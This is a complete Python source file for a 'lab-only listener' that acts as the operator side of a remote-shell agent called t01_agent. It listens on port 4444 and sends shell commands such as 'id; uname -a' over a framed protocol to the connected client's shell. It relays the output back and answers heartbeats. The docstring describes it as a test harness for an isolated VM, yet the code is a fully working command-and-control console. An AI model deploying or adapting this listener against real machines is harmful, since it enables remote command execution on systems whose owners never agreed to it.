#!/usr/bin/env python3
"""Lab-only listener for t01_agent.

Frame protocol (integers big-endian):
    [1 byte type][4 byte payload length][payload]
    0x00 HELLO, 0x01 STDIN, 0x02 STDOUT, 0x03 HEARTBEAT, 0x04 HBACK

Usage:
    python3 listener.py --port 4444 --exec 'id; uname -a' --wait 3
    python3 listener.py --port 4444          # interactive: typed lines go to the client

This is a test harness for an isolated VM, not a hardened C2 server.
"""
import argparse
import os
import select
import socket
import struct
import sys
import time

FT_HELLO, FT_STDIN, FT_STDOUT, FT_HB, FT_HBACK = 0, 1, 2, 3, 4
MAX_FRAME = 65535


def frame(ftype: int, payload: bytes = b"") -> bytes:
    return bytes([ftype]) + struct.pack(">I", len(payload)) + payload


def log(msg: str) -> None:
    print(f"[listener] {msg}", file=sys.stderr, flush=True)


def main() -> int:
    ap = argparse.ArgumentParser(description="Lab listener for t01_agent")
    ap.add_argument("--bind", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=4444)
    ap.add_argument("--exec", dest="cmd", default=None,
                    help="command to send right after connect")
    ap.add_argument("--wait", type=float, default=2.0,
                    help="seconds to collect output in --exec mode")
    args = ap.parse_args()

    stdin_fd = None
    try:
        stdin_fd = sys.stdin.fileno()
    except (AttributeError, OSError):
        pass

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((args.bind, args.port))
    srv.listen(1)
    log(f"listening on {args.bind}:{args.port}")

    conn, addr = srv.accept()
    log(f"session from {addr[0]}:{addr[1]}")

    buf = b""
    deadline = None
    if args.cmd is not None:
        time.sleep(0.2)          # let the client spawn its shell
        conn.sendall(frame(FT_STDIN, (args.cmd + "\n").encode()))
        deadline = time.time() + args.wait
        log(f"sent: {args.cmd}")

    try:
        while True:
            if deadline is not None and time.time() >= deadline:
                break
            watch = [conn]
            if stdin_fd is not None:
                watch.append(stdin_fd)
            try:
                ready, _, _ = select.select(watch, [], [], 1.0)
            except InterruptedError:
                continue

            if conn in ready:
                data = conn.recv(65536)
                if not data:
                    log("client closed")
                    break
                buf += data
                while len(buf) >= 5:
                    ftype = buf[0]
                    flen = struct.unpack(">I", buf[1:5])[0]
                    if flen > MAX_FRAME:
                        log("bad frame length")
                        return 2
                    if len(buf) < 5 + flen:
                        break
                    payload = buf[5:5 + flen]
                    buf = buf[5 + flen:]
                    if ftype == FT_STDOUT:
                        sys.stdout.buffer.write(payload)
                        sys.stdout.buffer.flush()
                    elif ftype == FT_HELLO:
                        log("hello: " + payload.decode("utf-8", "replace"))
                    elif ftype == FT_HB:
                        conn.sendall(frame(FT_HBACK, payload))
                        log("heartbeat received")

            if stdin_fd is not None and stdin_fd in ready:
                line = os.read(stdin_fd, 4096)
                if not line:
                    stdin_fd = None
                else:
                    conn.sendall(frame(FT_STDIN, line))
    finally:
        conn.close()
        srv.close()
        log("closed")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
